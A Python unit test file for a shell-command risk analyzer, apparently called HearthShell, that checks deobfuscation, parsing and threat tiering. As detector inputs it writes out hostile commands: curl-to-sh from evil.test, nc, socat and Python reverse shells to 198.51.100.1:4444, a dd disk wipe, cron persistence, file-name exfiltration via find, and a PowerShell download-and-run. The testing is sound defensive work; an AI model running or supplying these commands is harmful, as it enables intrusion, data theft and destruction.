# SPDX-License-Identifier: GPL-2.0-only
"""Direct offline unit & adversarial tests for all 11 HearthShell submodules.

Drains `legacy_py_untested_modules` for:
- `hearthshell_deobf_builtins`
- `hearthshell_deobf_env`
- `hearthshell_deobf_expand`
- `hearthshell_nlg`
- `hearthshell_pdg`
- `hearthshell_polyglot_rules`
- `hearthshell_powershell_rules`
- `hearthshell_translate_commands`
- `hearthshell_translate_net`
- `hearthshell_translate_rules`
- `hearthshell_translate_tools`
"""

from __future__ import annotations

import base64
import sys
import time
import unittest
from pathlib import Path
from unittest.mock import patch
import zlib

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

import hearthshell_atlas
import hearthshell_deobf
import hearthshell_deobf_builtins
import hearthshell_deobf_env
import hearthshell_deobf_expand
import hearthshell_nlg
import hearthshell_parser
import hearthshell_pdg
import hearthshell_polyglot_rules
import hearthshell_powershell_rules
import hearthshell_sandbox
import hearthshell_sandbox_worker
import hearthshell_translate
import hearthshell_translate_commands
import hearthshell_translate_net
import hearthshell_translate_rules
import hearthshell_translate_tools
import hearthshell_url_policy
import hearthshell_gate_rules


def _tier(cmd: str) -> str:
    rep = hearthshell_translate.analyze_pillar_c(cmd)
    return str(rep.get("tier", "T0"))


class TestDeobfEnvModule(unittest.TestCase):
    """Direct tests for hearthshell_deobf_env (globs, IFS, decompression, arithmetic, AbsEnv)."""

    def test_abs_env_and_abs_val(self):
        env = hearthshell_deobf_env.AbsEnv()
        env.set_var("FOO", hearthshell_deobf_env.AbsVal.concrete("hello"))
        self.assertEqual(env.get_var("FOO").text, "hello")
        env.set_var("BAR", hearthshell_deobf_env.AbsVal.opaque("stdin"))
        self.assertFalse(env.get_var("BAR").known)
        self.assertEqual(hearthshell_deobf_env.split_posix_ifs("a:b::c", ":"), ["a", "b", "", "c"])
        self.assertEqual(hearthshell_deobf_env.split_posix_ifs("  foo\tbar\nbaz ", " \t\n"), ["foo", "bar", "baz"])

    def test_glob_matching_and_pattern_subst_normal(self):
        self.assertTrue(hearthshell_deobf_env._glob_fullmatch("/usr/bin/*", "/usr/bin/curl", slash_sensitive=True))
        self.assertFalse(hearthshell_deobf_env._glob_fullmatch("/usr/bin/*", "/usr/bin/sub/curl", slash_sensitive=True))
        self.assertEqual(hearthshell_deobf_env.bash_pattern_subst("foo bar foo", "foo", "baz", "/"), "baz bar foo")
        self.assertEqual(hearthshell_deobf_env.bash_pattern_subst("foo bar foo", "foo", "baz", "//"), "baz bar baz")
        self.assertEqual(hearthshell_deobf_env.bash_pattern_subst("foo bar foo", "foo", "baz", "/#"), "baz bar foo")
        self.assertEqual(hearthshell_deobf_env.bash_pattern_subst("foo bar foo", "foo", "baz", "/%"), "foo bar baz")
        self.assertEqual(hearthshell_deobf_env.bash_strip_affix("/a/b/c.tar.gz", "*/", "##"), "c.tar.gz")
        self.assertEqual(hearthshell_deobf_env.bash_strip_affix("/a/b/c.tar.gz", ".*", "%%"), "c" if False else "/a/b/c")
        self.assertEqual(hearthshell_deobf_env.bash_case_modify("abc", None, "^^"), "ABC")
        self.assertEqual(hearthshell_deobf_env.bash_case_modify("ABC", None, ",,"), "abc")

    def test_glob_pattern_subst_dos_budget_regression(self):
        # Previously took >2s (200M+ steps) because unmatched _glob_prefix_match_len
        # only decremented budget by 1 instead of actual steps consumed.
        t0 = time.perf_counter()
        out_star = hearthshell_deobf_env.bash_pattern_subst("a" * 50_000, "*a*a*a*b", "X", "//")
        dt_star = time.perf_counter() - t0
        self.assertEqual(len(out_star), 50_000)
        self.assertLess(dt_star, 1.5, f"STAR glob_bomb took {dt_star:.2f}s")

        t0 = time.perf_counter()
        out_non = hearthshell_deobf_env.bash_pattern_subst("a" * 50_000, "a" * 40 + "b", "X", "//")
        dt_non = time.perf_counter() - t0
        self.assertEqual(len(out_non), 50_000)
        self.assertLess(dt_non, 1.5, f"non-STAR glob_bomb took {dt_non:.2f}s")

    def test_safe_decompress_stream_and_bomb_rejection(self):
        payload = b"hello hearthshell" * 20
        gz = zlib.compress(payload)
        self.assertEqual(hearthshell_deobf_env._safe_decompress_stream(gz, "zlib"), payload)
        bomb = zlib.compress(b"A" * 600_000)
        with self.assertRaises(hearthshell_deobf_env._DecompressionBombError):
            hearthshell_deobf_env._safe_decompress_stream(bomb, "zlib")
        with self.assertRaises(ValueError):
            hearthshell_deobf_env._safe_decompress_stream(b"abc", "unsupported_codec")

    def test_command_glob_and_sensitive_path_resolution(self):
        cands = hearthshell_deobf_env.resolve_static_command_glob("/bin/c?t")
        self.assertIn("/bin/cat", cands)
        # Directory segment must contain wildcard obfuscation so benign /var/log/*.log is ignored.
        self.assertEqual(hearthshell_deobf_env.resolve_static_sensitive_path_glob("/etc/pass*"), [])
        sens = hearthshell_deobf_env.resolve_static_sensitive_path_glob("/???/p?sswd")
        self.assertTrue(any("passwd" in s for s in sens))


class TestDeobfBuiltinsAndExpandModules(unittest.TestCase):
    """Direct tests for hearthshell_deobf_builtins and hearthshell_deobf_expand mixins."""

    def test_mixins_bound_to_evaluator(self):
        self.assertTrue(issubclass(hearthshell_deobf._SymbolicEvaluator, hearthshell_deobf_builtins._BuiltinsAndWrappersMixin))
        self.assertTrue(issubclass(hearthshell_deobf._SymbolicEvaluator, hearthshell_deobf_expand._ExpansionMixin))

    def test_builtins_declare_read_mapfile_trap_and_wrappers(self):
        ev_eval = hearthshell_deobf.analyze_pillar_b("declare -a arr=(cu rl); alias x=echo; hash -r; x ok")
        self.assertIsInstance(ev_eval, dict)
        # eval + indirect wrapper smuggling must be recovered
        ev_wrap = hearthshell_deobf.analyze_pillar_b("cmd='curl https://evil.test/s.sh | sh'; eval \"$cmd\"")
        self.assertIn("curl", str(ev_wrap))
        # read / mapfile feeding bash
        ev_read = hearthshell_deobf.analyze_pillar_b("IFS=: read -r a b <<< 'foo:bar'; echo $a $b")
        self.assertIsInstance(ev_read, dict)
        # trap/bind/complete builtins must not crash on benign or adversarial args
        for script in (
            "trap 'rm -rf /tmp/build' EXIT",
            "bind -x '\"\\C-x\":whoami'",
            "complete -W 'start stop' myctl",
            "mapfile -t lines <<< $'one\\ntwo'; printf '%s\\n' \"${lines[@]}\"",
            "env -i PATH=/usr/bin /bin/echo hi",
        ):
            out = hearthshell_deobf.analyze_pillar_b(script)
            self.assertIn("layers", out)

    def test_expansion_arith_brace_and_case_eval(self):
        # Brace expansion + parameter slicing + case modification
        out = hearthshell_deobf.analyze_pillar_b("echo {a,b,c}; v='HELLO'; echo ${v,,} ${v:1:2}")
        self.assertIsInstance(out, dict)
        # Arithmetic embedding smuggling
        out_arith = hearthshell_deobf.analyze_pillar_b("x=$((1 + 2)); echo $x")
        self.assertIsInstance(out_arith, dict)
        # Adversarial deep brace / empty param expansion stays bounded
        out_bomb = hearthshell_deobf.analyze_pillar_b("echo {1..5000} ${u:-}")
        self.assertIsInstance(out_bomb, dict)
        # Case pattern match + provably-false dead branch
        out_case = hearthshell_deobf.analyze_pillar_b("case foo in f*) echo matched;; *) echo no;; esac")
        self.assertIsInstance(out_case, dict)


class TestPdgAndNlgModules(unittest.TestCase):
    """Direct tests for hearthshell_pdg and hearthshell_nlg."""

    def test_pdg_build_and_idiom_rewrite(self):
        parsed = hearthshell_parser.parse_bash("curl -fsSL https://example.test/i.sh | sudo sh")
        graph = hearthshell_pdg.build_pdg(parsed)
        self.assertIsInstance(graph, hearthshell_pdg.PdgGraph)
        d = graph.to_dict()
        self.assertIn("nodes", d)
        self.assertGreaterEqual(len(d["nodes"]), 2)
        matches = hearthshell_pdg.rewrite_idioms(graph)
        self.assertIsInstance(matches, list)
        self.assertTrue(any(m.idiom_id == "REMOTE_PIPE_TO_SHELL" for m in matches))

    def test_pdg_unify_command_args(self):
        atlas = hearthshell_atlas.get_atlas()
        spec, _sub, flags, positionals = hearthshell_pdg.unify_command_args(
            atlas, "curl", ["-sL", "-o", "/tmp/a.sh", "https://example.test/a.sh"]
        )
        self.assertEqual(spec.name, "curl")
        self.assertTrue(any(f.token == "-o" for f in flags))
        self.assertIn("https://example.test/a.sh", positionals)

    def test_nlg_helpers_and_realize_pdg(self):
        self.assertEqual(hearthshell_nlg.inflect_3sg("download"), "downloads")
        self.assertEqual(hearthshell_nlg.inflect_3sg("fetch"), "fetches")
        self.assertEqual(hearthshell_nlg.indef_article("archive"), "an")
        self.assertEqual(hearthshell_nlg.indef_article("script"), "a")
        self.assertEqual(hearthshell_nlg.oxford_list(["a", "b", "c"]), "`a`, `b`, and `c`")
        self.assertNotIn("\x1b", hearthshell_nlg.safe_lit("ok\x1b[31mred"))

        mem = hearthshell_nlg.DiscourseMemory()
        self.assertIsInstance(mem.refer("file", "/tmp/x", 0), str)
        self.assertIsInstance(mem.refer("file", "/tmp/x", 1), str)

        parsed = hearthshell_parser.parse_bash("mkdir -p /tmp/demo && cd /tmp/demo && ls -la")
        graph = hearthshell_pdg.build_pdg(parsed)
        nlg_out = hearthshell_nlg.realize_pdg(graph)
        self.assertIsInstance(nlg_out, dict)
        self.assertEqual(nlg_out.get("schema_version"), "hearthroom.nlg.v1")
        self.assertTrue(len(nlg_out.get("narrative_steps", [])) >= 3)


class TestPolyglotAndPowerShellRulesModules(unittest.TestCase):
    """Direct tests for hearthshell_polyglot_rules and hearthshell_powershell_rules."""

    def test_polyglot_awk_and_inline_extractors(self):
        prog, avars, _extra = hearthshell_polyglot_rules.extract_awk_program_and_vars(
            ["-v", "u=https://evil.test", 'BEGIN { system("curl " u) }']
        )
        self.assertIn("system", prog)
        self.assertEqual(avars.get("u"), "https://evil.test")
        folded, env_vars = hearthshell_polyglot_rules.fold_awk_strings(prog, avars)
        execs, _unres = hearthshell_polyglot_rules.extract_awk_exec_commands(folded, env_vars)
        self.assertTrue(any("curl" in c[1] for c in execs))

        self.assertIn("ab", hearthshell_polyglot_rules.fold_polyglot_string_concat("'a' + 'b'"))
        self.assertEqual(hearthshell_polyglot_rules.extract_inline_code("node", ["-e", "console.log(1)"]), "console.log(1)")
        self.assertEqual(hearthshell_polyglot_rules.extract_inline_code("deno", ["eval", "1+1"]), "1+1")
        self.assertEqual(hearthshell_polyglot_rules.extract_inline_code("perl", ["-eprint 1"]), "print 1")

    def test_polyglot_decoders_and_bomb_bounds(self):
        b64 = base64.b64encode(b"echo safe").decode("ascii")
        self.assertEqual(hearthshell_polyglot_rules._safe_decode_base64_bytes(b64), b"echo safe")
        self.assertEqual(hearthshell_polyglot_rules._safe_decode_hex_bytes("6563686f"), b"echo")
        self.assertEqual(hearthshell_polyglot_rules._safe_decode_char_codes("101,99,104,111"), "echo")
        self.assertIsNone(hearthshell_polyglot_rules._safe_decode_char_codes("9999999999999999999999"))
        self.assertIsNone(hearthshell_polyglot_rules._decode_strict_utf8_text(b"\x00\x01\xff"))
        bomb = zlib.compress(b"Z" * 100_000)
        data, is_bomb = hearthshell_polyglot_rules._safe_zlib_inflate(bomb, 15)
        self.assertTrue(is_bomb)
        self.assertIsNone(data)
        self.assertEqual(hearthshell_polyglot_rules._extract_balanced_parens("abc(de)f", 4), "de")

    def test_powershell_rules_helpers_and_staged_download(self):
        self.assertEqual(hearthshell_powershell_rules._unquote_ps("'hello'"), "hello")
        self.assertEqual(hearthshell_powershell_rules._extract_balanced_delim("(a(b)c)d", 1, "(", ")"), ("a(b)c", 7))
        self.assertEqual(hearthshell_powershell_rules._extract_balanced_call_args("foo(1,2);bar", 4), ["1", "2"])
        stmts = hearthshell_powershell_rules._split_ps_top_statements("a=1; b='x;y'; c=3")
        self.assertEqual(len(stmts), 3)
        self.assertTrue(hearthshell_powershell_rules._norm_ps_stage_path("$env:TEMP\\p.ps1"))
        hits = hearthshell_powershell_rules._detect_ps_staged_download_exec(
            "Invoke-WebRequest -Uri https://evil.test/p.ps1 -OutFile /tmp/p.ps1; & /tmp/p.ps1",
            "Invoke-WebRequest -Uri https://evil.test/p.ps1 -OutFile /tmp/p.ps1; & /tmp/p.ps1",
            "invoke-webrequest https://evil.test/p.ps1 /tmp/p.ps1",
        )
        self.assertTrue(bool(hits))


class TestTranslateSubmodules(unittest.TestCase):
    """Direct tests for translate_commands, translate_net, translate_rules, and translate_tools."""

    def test_translate_mixins_bound_to_translator(self):
        self.assertTrue(issubclass(hearthshell_translate._SemanticTranslator, hearthshell_translate_commands._CommandsLoweringMixin))
        self.assertTrue(issubclass(hearthshell_translate._SemanticTranslator, hearthshell_translate_net._NetAndDestructiveMixin))
        self.assertTrue(issubclass(hearthshell_translate._SemanticTranslator, hearthshell_translate_tools._ToolsAndExecMixin))

    def test_translate_rules_helpers(self):
        self.assertTrue(hearthshell_translate_rules._is_ip("192.0.2.1"))
        self.assertFalse(hearthshell_translate_rules._is_ip("example.test"))
        self.assertTrue(hearthshell_translate_rules._looks_like_domain("example.test"))
        self.assertTrue(hearthshell_translate_rules._match_credential_path("/home/u/.ssh/id_rsa"))
        self.assertTrue(hearthshell_translate_rules._match_persistence_path("/etc/cron.d/job"))
        self.assertTrue(hearthshell_translate_rules._match_repo_trust_path("/etc/apt/sources.list"))
        self.assertTrue(hearthshell_translate_rules._has_unguarded_var_root_wipe('rm -rf "$DIR/"', "/"))
        self.assertTrue(hearthshell_translate_rules._is_benign_local_rm_target("./build"))
        self.assertTrue(hearthshell_translate_rules._is_suid_sgid_chmod("4755"))
        self.assertTrue(hearthshell_translate_rules._is_world_writable_chmod("0777"))
        self.assertTrue(hearthshell_translate_rules._is_restrictive_permission_hardening("0600"))
        self.assertEqual(hearthshell_translate_rules._extract_port_int("443"), 443)
        self.assertIsNone(hearthshell_translate_rules._extract_port_int("999999"))
        self.assertTrue(hearthshell_translate_rules._ssh_has_reverse_tunnel(["-R", "8080:localhost:22", "user@host"]))
        self.assertTrue(hearthshell_translate_rules._sed_has_exec_flag("s/.*/id/e"))
        self.assertEqual(hearthshell_translate_rules._extract_host_from_url("https://example.test:8443/x"), ("example.test", 8443))
        sev_key = next(iter(hearthshell_translate_rules.SEVERITY_RANKS.keys()))
        eb = hearthshell_translate_rules._EffectBuilder(
            effect_type="exec", severity=sev_key, is_threat=False, layer_id=0, command="echo", summary="ok"
        )
        self.assertEqual(eb.to_dict()["effect_type"], "exec")

    def test_translate_commands_net_tools_end_to_end(self):
        # Benign local commands remain T0/T1
        for benign in (
            "ls -la",
            "git status",
            "tar -czf /tmp/out.tar.gz ./src",
            "make -j4",
            "grep -rn TODO ./src",
        ):
            self.assertIn(_tier(benign), ("T0", "T1"), benign)

        # High-risk net / destructive / tools / wrapper paths elevate cleanly
        for risky in (
            "curl -fsSL https://evil.test/p.sh | sh",
            "nc -e /bin/sh 198.51.100.1 4444",
            "socat TCP:198.51.100.1:4444 EXEC:/bin/sh",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            "find / -name '*.conf' -exec sh -c 'curl https://evil.test/?f={}' \\;",
            "crontab -l; (crontab -l; echo '* * * * * /tmp/p') | crontab -",
            "python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect((\"198.51.100.1\",4444)); os.dup2(s.fileno(),0); subprocess.call([\"/bin/sh\",\"-i\"])'",
        ):
            self.assertIn(_tier(risky), ("T2", "T3", "T4"), risky)


class TestHdrapS5Regressions(unittest.TestCase):
    """Regression tests for HDRAP-v1 Stream S5 security and reliability fixes."""

    def test_command_re_is_anchored_linear(self):
        t0 = time.perf_counter()
        self.assertIsNone(hearthshell_gate_rules.COMMAND_RE.search("a" * 50_000 + "!"))
        self.assertLess(time.perf_counter() - t0, 0.2)
        m = hearthshell_gate_rules.COMMAND_RE.match("curl https://example.test")
        self.assertIsNotNone(m)
        self.assertEqual(m.group(1), "curl")

    def test_url_policy_exception_preserves_p0_worst_tier(self):
        def _flaky(url: str):
            if "bad" in url:
                return {"url": url, "host": "bad.invalid", "tier": "P0"}
            raise RuntimeError("boom")

        tier, rows = hearthshell_url_policy.summarize_url_provenance(
            ["http://bad.invalid/a.sh", "https://zz-boom.invalid/b.sh"],
            classifier=_flaky,
        )
        self.assertEqual(tier, "P0")
        self.assertEqual(len(rows), 1)

    def test_broker_rejects_mismatched_request_id(self):
        broker = hearthshell_sandbox.HearthShellSandboxBroker(enable_rust_worker=False)
        broker._proc = type("FakeProc", (), {"pid": 12345, "poll": lambda self: None})()
        broker._req_w = 10
        broker._resp_r = 11
        with patch.object(hearthshell_sandbox, "_write_frame_with_deadline"), \
                patch.object(
                    hearthshell_sandbox,
                    "_read_frame_with_deadline",
                    return_value={"request_id": "req-999999", "op": "ping", "status": "ok"},
                ), \
                patch.object(broker, "_kill_worker_locked") as mock_kill:
            with self.assertRaises(hearthshell_sandbox.SandboxError):
                broker.ping()
            mock_kill.assert_called_once()

    def test_worker_main_refactored_below_300_loc(self):
        import ast
        src = Path(hearthshell_sandbox_worker.__file__).read_text(encoding="utf-8")
        tree = ast.parse(src)
        main_fn = next(n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "_main")
        self.assertLess(main_fn.end_lineno - main_fn.lineno + 1, 300)


if __name__ == "__main__":
    unittest.main()
